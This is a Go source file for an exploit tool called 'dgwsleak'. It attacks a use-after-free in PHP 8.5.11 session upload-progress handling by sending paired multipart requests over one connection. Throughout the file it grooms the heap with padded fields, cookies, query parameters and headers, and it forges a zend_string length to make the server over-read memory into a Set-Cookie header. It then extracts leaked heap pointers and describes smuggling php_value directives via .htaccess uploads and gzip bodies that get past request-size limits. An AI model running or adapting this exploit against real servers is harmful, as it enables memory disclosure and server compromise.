package main

// dgwsleak sends a producer request and a consumer request for the PHP 8.5.11
// ZendMM free-list bug over a single TCP connection, so both are served by the
// same prefork child. The published exploit uses one connection per request,
// which lets the pair land on different children when the target runs more than
// one worker. It reports the Set-Cookie length, which is the stage-1 observable:
// 32 bytes means no over-read, over 1000 means the forged zend_string len took.

import (
	"bufio"
	"bytes"
	"compress/gzip"
	"crypto/tls"
	"encoding/binary"
	"flag"
	"fmt"
	"io"
	"log"
	"net"
	"net/textproto"
	"os"
	"sort"
	"strconv"
	"strings"
	"time"
)

type part struct {
	name     string
	filename string
	data     []byte
	// runLen/runChar express a part as a repeated byte, which avoids
	// materialising gigabytes for the gzip path.
	runLen  int
	runChar byte
}

// payload returns the part's bytes, materialising a run only when needed.
func (p part) payload() []byte {
	if p.data != nil {
		return p.data
	}
	return bytesN(p.runLen, p.runChar)
}

// writeChunk and writeDelay throttle the request body so the upload stalls.
var (
	writeChunk = 1 << 20
	writeDelay = time.Duration(0)
	// gzipBody sends the body with Content-Encoding: gzip, which lets the
	// decompressed field outgrow Apache's 1 GiB LimitRequestBody.
	gzipBody = false
	// gzipCons compresses the consumer body too, so the two can be varied apart.
	gzipCons = false
	// prodGap is the pause between the producer's response and the consumer
	// request on the same keep-alive connection.
	prodGap = 200 * time.Millisecond
	// hdrN extra request headers of hdrLen bytes each, to match the allocations
	// the ingress proxy's X-Forwarded-* headers cost the child per request.
	hdrN    = 0
	hdrLen  = 8
	hdrName = "X-Pad"
)

func buildMultipart(parts []part, boundary string) []byte {
	out := make([]byte, 0, 1<<16)
	for _, p := range parts {
		out = append(out, "--"...)
		out = append(out, boundary...)
		out = append(out, "\r\nContent-Disposition: form-data; name=\""...)
		out = append(out, p.name...)
		out = append(out, '"')
		if p.filename != "" {
			out = append(out, "; filename=\""...)
			out = append(out, p.filename...)
			out = append(out, '"')
			out = append(out, "\r\nContent-Type: application/octet-stream"...)
		}
		out = append(out, "\r\n\r\n"...)
		out = append(out, p.payload()...)
		out = append(out, "\r\n"...)
	}
	out = append(out, "--"...)
	out = append(out, boundary...)
	out = append(out, "--\r\n"...)
	return out
}

// buildMultipartGz compresses a multipart body without materialising the
// huge field: each part's bytes are streamed through the compressor in 1 MiB
// pieces, so a 32 GiB field costs one buffer.
func buildMultipartGz(parts []part, boundary string) []byte {
	var buf bytes.Buffer
	zw, err := gzip.NewWriterLevel(&buf, gzip.BestSpeed)
	if err != nil {
		log.Fatal(err)
	}
	var piece [1 << 20]byte
	head := func(p part) {
		zw.Write([]byte("--" + boundary + "\r\nContent-Disposition: form-data; name=\"" + p.name + "\""))
		if p.filename != "" {
			zw.Write([]byte("; filename=\"" + p.filename + "\"\r\nContent-Type: application/octet-stream"))
		}
		zw.Write([]byte("\r\n\r\n"))
	}
	for _, p := range parts {
		head(p)
		if p.data != nil {
			zw.Write(p.data)
		} else {
			for off := 0; off < p.runLen; off += len(piece) {
				n := min(len(piece), p.runLen-off)
				if p.runChar != 'B' {
					for i := 0; i < n; i++ {
						piece[i] = p.runChar
					}
				}
				zw.Write(piece[:n])
			}
		}
		zw.Write([]byte("\r\n"))
	}
	zw.Write([]byte("--" + boundary + "--\r\n"))
	if err := zw.Close(); err != nil {
		log.Fatal(err)
	}
	return buf.Bytes()
}

// buildBody picks the encoded form the caller asked for.
func buildBody(parts []part, boundary string, gz bool) []byte {
	if gz {
		return buildMultipartGz(parts, boundary)
	}
	return buildMultipart(parts, boundary)
}

// gzipAll compresses a body for the Content-Encoding: gzip path. The huge
// field is one repeated character, so the compressed body is far below
// Apache's 1 GiB LimitRequestBody while PHP still allocates the full field.
func gzipAll(b []byte) []byte {
	var buf bytes.Buffer
	zw, err := gzip.NewWriterLevel(&buf, gzip.BestSpeed)
	if err != nil {
		log.Fatal(err)
	}
	if _, err := zw.Write(b); err != nil {
		log.Fatal(err)
	}
	if err := zw.Close(); err != nil {
		log.Fatal(err)
	}
	return buf.Bytes()
}

// rotateParts is the published tool's worker rotation: 1001 fields of 3000
// bytes reset the prefork child's heap before stage 1 lays out the groom.
func rotateParts(size int) []part {
	parts := make([]part, 0, 1001)
	for i := 0; i < 1001; i++ {
		name := fmt.Sprintf("f%04d", i)
		if len(name) > 5 {
			name = name[:5]
		}
		parts = append(parts, part{name: name, data: bytesN(size, 'V')})
	}
	return parts
}

// sessionName is the POST field and cookie name PHP uses; the lab ruler
// renames session.name, so -sname must match it there.
var sessionName = "PHPSESSID"

// progressName is the upload-progress POST field; the lab ruler renames
// session.upload_progress.name, so -pname must match it there.
var progressName = "PHP_SESSION_UPLOAD_PROGRESS"

// pvLen is the length of the posted upload-progress value. PHP stores the
// progress entry under upload_progress.prefix + value, so this length sets the
// size of the session data that gets serialized and therefore the size class of
// the chunk the freed arData slot is reused for.
var pvLen = 3

// queryExtra is appended to the request path so PHP allocates $_GET entries
// before the script starts the session, and cookieExtra adds pairs to the
// Cookie header, which PHP parses into the same arena. Both change what
// occupies the freed slot between the free and the re-read.
var queryExtra, cookieExtra string

// cookieSession also presents the session id in the Cookie header, which is
// where PHP looks first. The POST field alone makes the handler take its
// fallback path, so the two sources can land the id in different chunks.
var cookieSession string

func buildQuery(count, size int) string {
	if count <= 0 {
		return ""
	}
	var b strings.Builder
	b.WriteString("?")
	for i := 0; i < count; i++ {
		if i > 0 {
			b.WriteString("&")
		}
		fmt.Fprintf(&b, "g%04d=", i)
		b.WriteString(strings.Repeat("q", max(1, size)))
	}
	return b.String()
}

func buildCookies(count, size int) string {
	if count <= 0 {
		return ""
	}
	var b strings.Builder
	for i := 0; i < count; i++ {
		if i > 0 {
			b.WriteString("; ")
		}
		fmt.Fprintf(&b, "c%04d=", i)
		b.WriteString(strings.Repeat("k", max(1, size)))
	}
	return b.String()
}

func pvBytes() []byte {
	if pvLen <= 3 {
		return []byte("pwn")[:max(1, pvLen)]
	}
	b := make([]byte, pvLen)
	copy(b, "pwn")
	for i := 3; i < pvLen; i++ {
		b[i] = 'p'
	}
	return b
}

func warmupParts() []part {
	return []part{
		{name: sessionName, data: []byte("attacksessionid0001")},
		{name: progressName, data: pvBytes()},
	}
}

func producerParts(hugeMB int) []part {
	parts := make([]part, 0, prodFields+5)
	for i := 0; i < prodFields; i++ {
		parts = append(parts, part{name: fmt.Sprintf("p%04d", i), data: []byte("x")})
	}
	parts = append(parts,
		part{name: sessionName, data: []byte{0}},
		part{name: progressName, data: pvBytes()},
	)
	// Each file part costs PHP a multipart_buffer read buffer plus an
	// rfc1867 temp file, so the count is an allocation axis of its own
	// between the producer's free and the consumer's re-read.
	for i := 0; i < fileParts; i++ {
		name := "f"
		if i > 0 {
			name = fmt.Sprintf("f%d", i)
		}
		parts = append(parts, part{name: name, filename: fileName, data: fileBytes()})
	}
	parts = append(parts, part{name: "big", runLen: hugeMB * 1024 * 1024, runChar: 'B'})
	return parts
}

func consumerParts(n, fillLen int) []part {
	parts := []part{
		{name: sessionName, data: []byte("attacksessionid0001")},
		{name: progressName, data: pvBytes()},
	}
	for i := 0; i < n; i++ {
		v := fmt.Sprintf("v%04d", i) + strings.Repeat("x", fillLen-5)
		if len(v) > fillLen {
			v = v[:fillLen]
		}
		parts = append(parts, part{name: strconv.Itoa(1000 + i), data: []byte(v)})
	}
	forge := make([]byte, 79+foff)
	for i := range forge {
		forge[i] = 'A'
	}
	// zend_string len at offset 0x10 (0x1000), and the marker byte the leak keys on.
	// zend_string.len occupies 8 bytes at 0x10 of the freed slot; the low
	// half-word alone leaves the high bits as filler and the over-read size
	// becomes garbage. -foff shifts the whole zend_string header when the
	// reused chunk starts at a different distance from the field payload.
	binary.LittleEndian.PutUint64(forge[0x10+foff:0x18+foff], ulen)
	forge[0x18+foff] = 'L'
	parts = append(parts, part{name: "1999", data: forge})
	return parts
}

func bytesN(n int, c byte) []byte {
	b := make([]byte, n)
	for i := range b {
		b[i] = c
	}
	return b
}

func bytes64() []byte { return bytesN(64, 'A') }

// post writes one request and reads its whole response. The write runs in its
// own goroutine because the worker can answer while the body is still going up.
func dialHost(host string, plain bool) (net.Conn, error) {
	if plain {
		return net.Dial("tcp", host)
	}
	return tls.Dial("tcp", host, &tls.Config{InsecureSkipVerify: true})
}

// reqTimeout is the per-request deadline, copied from -timeout in main.
var reqTimeout = 180 * time.Second

// ulen is the forged zend_string.len, copied from -ulen in main. The free-list
// size class the corrupted chunk lands in follows this value, so it is a knob
// worth sweeping when the default 0x1000 does not reuse the freed slot.
var ulen uint64 = 0x1000

// foff shifts the forged zend_string header inside the reused chunk. The
// remote build and the official php:8.5.11-apache build can place the chunk
// payload at a different distance from the multipart field payload, which
// would make the len store land in the wrong word.
var foff int = 0

// fileSize and fileName size and name the $_FILES part of the producer. The
// page prints "fp as $fp", so the upload's file pointer is live in the request;
// the part's length is another allocation competing for the freed arData slot.
var fileSize = 64
var fileName = "a.txt"

// fileParts is how many file parts the producer posts. More parts mean more
// temp files and more multipart buffers alive at the fatal point.
var fileParts = 1

// prodFields is how many filler fields the producer posts. Crossing
// max_input_vars makes PHP warn at request startup, which is the
// INI-diagnostics consumer reading the stale pointer.
var prodFields = 1001

// fileContent, when set, replaces the filler bytes of the $_FILES part. It is
// how an .htaccess upload actually carries php_value directives: without it the
// uploaded file is just 'F' repeated, which Apache reads as inert directives.
var fileContent []byte

func fileBytes() []byte {
	if len(fileContent) == 0 {
		return bytesN(fileSize, 'F')
	}
	if fileSize <= len(fileContent) {
		return fileContent[:fileSize]
	}
	// Pad past the directives with filler so the same part can size the heap.
	b := make([]byte, fileSize)
	copy(b, fileContent)
	for i := len(fileContent); i < fileSize; i++ {
		b[i] = 'F'
	}
	return b
}

// oneShot sends a single request on its own connection, matching the
// published tool's per-request connection model.
func oneShot(host string, plain bool, path string, body []byte, boundary string) {
	conn, err := dialHost(host, plain)
	if err != nil {
		return
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(2 * reqTimeout))
	br := bufio.NewReaderSize(conn, 1<<20)
	_, _, _ = post(conn, br, host, path, body, boundary, "close", gzipBody)
}

func post(conn net.Conn, br *bufio.Reader, host, path string, body []byte, boundary string, keepalive string, gz bool) (int, []byte, error) {
	hdr := "POST " + path + queryExtra + " HTTP/1.1\r\n" +
		"Host: " + host + "\r\n" +
		"Content-Type: multipart/form-data; boundary=" + boundary + "\r\n"
	for i := 0; i < hdrN; i++ {
		hdr += hdrName + strconv.Itoa(i) + ": " + string(bytes.Repeat([]byte{'v'}, hdrLen)) + "\r\n"
	}
	if gz {
		hdr += "Content-Encoding: gzip\r\n"
	}
	hdr += "Content-Length: " + strconv.Itoa(len(body)) + "\r\n" +
		"Connection: " + keepalive + "\r\n"
	if cookieExtra != "" || cookieSession != "" {
		var cvals []string
		if cookieSession != "" {
			cvals = append(cvals, sessionName+"="+cookieSession)
		}
		if cookieExtra != "" {
			cvals = append(cvals, cookieExtra)
		}
		hdr += "Cookie: " + strings.Join(cvals, "; ") + "\r\n"
	}
	hdr += "\r\n"
	errc := make(chan error, 1)
	go func() {
		_, werr := io.WriteString(conn, hdr)
		if werr != nil {
			errc <- werr
			return
		}
		// Writing in throttled chunks makes the upload stall, which is what
		// triggers php_session_rfc1867_update() more than once: each FILE_DATA
		// event more than min_freq after the last one re-initialises the session
		// and frees the HashTable the handler still caches pointers into.
		for off := 0; off < len(body); off += writeChunk {
			end := off + writeChunk
			if end > len(body) {
				end = len(body)
			}
			if _, werr = conn.Write(body[off:end]); werr != nil {
				errc <- werr
				return
			}
			if writeDelay > 0 {
				time.Sleep(writeDelay)
			}
		}
		errc <- nil
	}()
	line, rerr := br.ReadString('\n')
	if rerr != nil {
		return 0, nil, rerr
	}
	fields := strings.Fields(line)
	status := 0
	if len(fields) >= 2 {
		status, _ = strconv.Atoi(fields[1])
	}
	tp := textproto.NewReader(br)
	mime, rerr := tp.ReadMIMEHeader()
	if rerr != nil {
		return status, nil, rerr
	}
	var bodyOut []byte
	if cl := mime.Get("Content-Length"); cl != "" {
		n, _ := strconv.Atoi(cl)
		bodyOut = make([]byte, n)
		if _, rerr = io.ReadFull(br, bodyOut); rerr != nil {
			return status, nil, rerr
		}
	} else if strings.EqualFold(mime.Get("Transfer-Encoding"), "chunked") {
		for {
			sizeLine, rerr := br.ReadString('\n')
			if rerr != nil {
				return status, nil, rerr
			}
			size, _ := strconv.ParseInt(strings.TrimSpace(sizeLine), 16, 64)
			if size <= 0 {
				break
			}
			chunk := make([]byte, size)
			if _, rerr = io.ReadFull(br, chunk); rerr != nil {
				return status, nil, rerr
			}
			bodyOut = append(bodyOut, chunk...)
			_, _ = br.ReadString('\n')
		}
	} else {
		bodyOut, rerr = io.ReadAll(br)
		if rerr != nil {
			return status, nil, rerr
		}
	}
	// Keep the header block in front of the body: the leak observable is a
	// Set-Cookie header, and re-serialising the parsed headers keeps it visible.
	var head strings.Builder
	for k, vs := range mime {
		for _, v := range vs {
			head.WriteString(k)
			head.WriteString(": ")
			head.WriteString(v)
			head.WriteString("\r\n")
		}
	}
	bodyOut = append([]byte(head.String()), bodyOut...)
	if werr := <-errc; werr != nil {
		return status, bodyOut, werr
	}
	return status, bodyOut, nil
}

// cookieValue returns the decoded PHPSESSID value from a response body that
// still carries the header block, matching the exploit's parser.
func cookieValue(raw []byte) []byte {
	s := string(raw)
	i := strings.Index(s, "Set-Cookie: ")
	if i < 0 {
		return nil
	}
	rest := s[i+len("Set-Cookie: "):]
	// The lab ruler renames session.name, so take the value whatever the
	// cookie is called. Prefer the canonical terminator the tool used, then
	// any attribute separator, then end of header.
	if eq := strings.Index(rest, "="); eq >= 0 && strings.Index(rest[:eq], "\r\n") < 0 {
		rest = rest[eq+1:]
	}
	switch {
	case strings.Contains(rest, "; path=/"):
		rest = rest[:strings.Index(rest, "; path=/")]
	case strings.Contains(rest, ";"):
		rest = rest[:strings.Index(rest, ";")]
	case strings.Contains(rest, "\r\n"):
		rest = rest[:strings.Index(rest, "\r\n")]
	}
	v, err := urlUnescape(rest)
	if err != nil {
		return []byte(rest)
	}
	return v
}

func urlUnescape(s string) ([]byte, error) {
	out := make([]byte, 0, len(s))
	for i := 0; i < len(s); i++ {
		if s[i] == '%' && i+2 < len(s) {
			b, err := strconv.ParseUint(s[i+1:i+3], 16, 8)
			if err != nil {
				return nil, err
			}
			out = append(out, byte(b))
			i += 2
			continue
		}
		if s[i] == '+' {
			out = append(out, ' ')
			continue
		}
		out = append(out, s[i])
	}
	return out, nil
}

// chunkBase reports the dominant 2MB-aligned heap pointer and how often it
// occurs, the same test chunk_base_from_cookie applies.
func chunkBase(raw []byte) (uint64, int) {
	counts := map[uint64]int{}
	for i := 0; i+8 <= len(raw); i++ {
		v := uint64(0)
		for k := 0; k < 8; k++ {
			v |= uint64(raw[i+k]) << (8 * k)
		}
		if v >= 0x7F0000000000 && v < 0x800000000000 {
			counts[v&^uint64(0x1FFFFF)]++
		}
	}
	if len(counts) == 0 {
		return 0, 0
	}
	type kv struct {
		k uint64
		v int
	}
	all := make([]kv, 0, len(counts))
	for k, v := range counts {
		all = append(all, kv{k, v})
	}
	sort.Slice(all, func(a, b int) bool { return all[a].v > all[b].v })
	return all[0].k, all[0].v
}

func main() {
	host := flag.String("host", "", "host:port of the target")
	path := flag.String("path", "/index.php", "request path")
	hugeMB := flag.Int("huge", 12, "size of the OOM field in MB")
	n := flag.Int("n", 841, "consumer filler field count")
	pairs := flag.Int("pairs", 1, "producer/consumer pairs per run")
	keepalive := flag.Bool("keepalive", true, "reuse one connection for the pair")
	timeout := flag.Duration("timeout", 180*time.Second, "deadline per request")
	chunk := flag.Int("chunk", 1<<20, "request body write chunk in bytes")
	gz := flag.Bool("gz", false, "send the producer body with Content-Encoding: gzip")
	gzcons := flag.Bool("gzcons", false, "also send the consumer body gzip-encoded")
	delay := flag.Duration("delay", 0, "pause between write chunks, e.g. 300ms")
	pgap := flag.Duration("pgap", 200*time.Millisecond, "pause between the producer response and the consumer request")
	predup := flag.Int("predup", 1, "producer passes before the consumer")
	fill := flag.Int("fill", 48, "consumer filler field length in bytes")
	plain := flag.Bool("plain", false, "use plain HTTP instead of HTTPS")
	warmup := flag.Bool("warmup", true, "send the session-initializing warm-up request first")
	rotate := flag.Bool("rotate", true, "send the worker-rotation request first")
	rotSize := flag.Int("rotsize", 3000, "field size of the rotation request in bytes")
	show := flag.Bool("show", false, "print the leading cookie bytes")
	dump := flag.String("dump", "", "write the producer and consumer bodies to this prefix")
	body := flag.String("body", "", "write the last pair's response bodies to this prefix")
	sname := flag.String("sname", "PHPSESSID", "session field and cookie name")
	pname := flag.String("pname", "PHP_SESSION_UPLOAD_PROGRESS", "upload progress POST field name")
	pvlen := flag.Int("pvlen", 3, "posted upload-progress value length; sizes the serialized session chunk")
	ulenFlag := flag.Int("ulen", 0x1000, "forged zend_string.len, picks the free-list size class")
	foffFlag := flag.Int("foff", 0, "shift the forged zend_string header by this many bytes")
	fsize := flag.Int("fsize", 64, "uploaded file part length in bytes")
	fname := flag.String("fname", "a.txt", "uploaded file part filename")
	fparts := flag.Int("fparts", 1, "number of file parts the producer posts")
	pn := flag.Int("pn", 1001, "producer filler field count; crossing max_input_vars triggers the startup warning")
	ffile := flag.String("ffile", "", "read the uploaded file part bytes from this local file")
	gn := flag.Int("gn", 0, "query-string parameter count; allocates $_GET entries")
	glen := flag.Int("glen", 8, "query-string parameter value length")
	cn := flag.Int("cn", 0, "extra Cookie header pairs; allocates cookie entries")
	clen := flag.Int("clen", 8, "extra Cookie header pair value length")
	ck := flag.String("ck", "", "also present the session id in the Cookie header, with this value")
	hn := flag.Int("hn", 0, "extra request headers to send, matching the proxy's forwarded headers")
	hlen := flag.Int("hlen", 8, "value length of each extra request header")
	hname := flag.String("hname", "X-Pad", "name prefix of the extra request headers")
	flag.Parse()
	gzipBody = *gz
	gzipCons = *gzcons
	cookieSession = *ck
	queryExtra = buildQuery(*gn, *glen)
	cookieExtra = buildCookies(*cn, *clen)
	sessionName = *sname
	progressName = *pname
	ulen = uint64(*ulenFlag)
	foff = *foffFlag
	pvLen = *pvlen
	fileSize = *fsize
	fileName = *fname
	fileParts = max(1, *fparts)
	prodFields = max(1, *pn)
	if *ffile != "" {
		b, err := os.ReadFile(*ffile)
		if err != nil {
			log.Fatalf("read -ffile: %v", err)
		}
		fileContent = b
	}
	reqTimeout = *timeout
	if *predup < 1 {
		*predup = 1
	}
	if *fill < 6 {
		*fill = 6
	}
	if *dump != "" {
		_ = os.WriteFile(*dump+".pro", buildMultipart(producerParts(*hugeMB), strings.Repeat("S", 17)), 0o644)
		_ = os.WriteFile(*dump+".con", buildMultipart(consumerParts(*n, *fill), strings.Repeat("B", 10)), 0o644)
		fmt.Printf("dumped %s.pro %s.con\n", *dump, *dump)
		return
	}
	writeChunk = *chunk
	if writeChunk <= 0 {
		writeChunk = 1 << 20
	}
	writeDelay = *delay
	prodGap = *pgap
	hdrN = *hn
	hdrLen = *hlen
	if *hname != "" {
		hdrName = *hname
	}
	if *host == "" {
		fmt.Fprintln(os.Stderr, "-host required")
		os.Exit(2)
	}
	bp := strings.Repeat("S", 17)
	bc := strings.Repeat("B", 10)
	// With -keepalive the whole run stays on one connection, so every pair
	// re-grooms the heap of the same busy prefork child.
	var kconn net.Conn
	var kbr *bufio.Reader
	if *keepalive {
		c, err := dialHost(*host, *plain)
		if err != nil {
			fmt.Printf("dial=%v\n", err)
			return
		}
		defer c.Close()
		_ = c.SetDeadline(time.Now().Add(time.Duration(*pairs+4) * *timeout))
		kconn = c
		kbr = bufio.NewReaderSize(c, 1<<20)
		if *rotate {
			_, _, _ = post(kconn, kbr, *host, *path, buildBody(rotateParts(*rotSize), bp, false), bp, "keep-alive", false)
			time.Sleep(300 * time.Millisecond)
		}
		if *warmup {
			bw := "BNDRY12345"
			_, _, _ = post(kconn, kbr, *host, *path, buildBody(warmupParts(), bw, false), bw, "keep-alive", false)
			time.Sleep(500 * time.Millisecond)
		}
	}
	for p := 0; p < *pairs; p++ {
		start := time.Now()
		var pstat, cstat int
		var craw, praw []byte
		var perr, cerr error
		if *keepalive {
			// Each stalled producer pass triggers another php_session_track_init()
			// free of the HashTable the handler caches pointers into.
			for k := 0; k < *predup; k++ {
				pstat, praw, perr = post(kconn, kbr, *host, *path, buildBody(producerParts(*hugeMB), bp, gzipBody), bp, "keep-alive", gzipBody)
			}
			time.Sleep(prodGap)
			cstat, craw, cerr = post(kconn, kbr, *host, *path, buildBody(consumerParts(*n, *fill), bc, gzipCons), bc, "keep-alive", gzipCons)
		} else {
			// The published exploit opens a fresh connection per request, which
			// lets the pair land on different prefork children.
			if *rotate {
				oneShot(*host, *plain, *path, buildMultipart(rotateParts(*rotSize), bp), bp)
				time.Sleep(300 * time.Millisecond)
			}
			if *warmup {
				bw := "BNDRY12345"
				oneShot(*host, *plain, *path, buildMultipart(warmupParts(), bw), bw)
				time.Sleep(500 * time.Millisecond)
			}
			conn1, err := dialHost(*host, *plain)
			if err != nil {
				fmt.Printf("pair=%d dial=%v\n", p, err)
				continue
			}
			_ = conn1.SetDeadline(time.Now().Add(2 * *timeout))
			br1 := bufio.NewReaderSize(conn1, 1<<20)
			pstat, praw, perr = post(conn1, br1, *host, *path, buildBody(producerParts(*hugeMB), bp, gzipBody), bp, "close", gzipBody)
			_ = conn1.Close()
			conn2, err := dialHost(*host, *plain)
			if err != nil {
				fmt.Printf("pair=%d dial2=%v\n", p, err)
				continue
			}
			_ = conn2.SetDeadline(time.Now().Add(2 * *timeout))
			br2 := bufio.NewReaderSize(conn2, 1<<20)
			cstat, craw, cerr = post(conn2, br2, *host, *path, buildBody(consumerParts(*n, *fill), bc, gzipCons), bc, "close", gzipCons)
			_ = conn2.Close()
		}
		ck := cookieValue(craw)
		base, hits := chunkBase(ck)
		if *body != "" && p == *pairs-1 {
			_ = os.WriteFile(*body+".pro", praw, 0o644)
			_ = os.WriteFile(*body+".con", craw, 0o644)
		}
		if *show {
			n := len(ck)
			if n > 64 {
				n = 64
			}
			fmt.Printf("cookie_prefix=%q\n", ck[:n])
		}
		tag := "short"
		if len(ck) >= 1000 && hits >= 8 {
			tag = "LEAK"
		} else if len(ck) > 32 {
			tag = "near"
		}
		fmt.Printf("pair=%d ka=%v huge=%dM n=%d prod=%d cons=%d cookie=%d mode=%#x hits=%d %s",
			p, *keepalive, *hugeMB, *n, pstat, cstat, len(ck), base, hits, tag)
		if perr != nil {
			fmt.Printf(" perr=%v", perr)
		}
		if cerr != nil {
			fmt.Printf(" cerr=%v", cerr)
		}
		fmt.Printf(" t=%.1fs\n", time.Since(start).Seconds())
	}
}
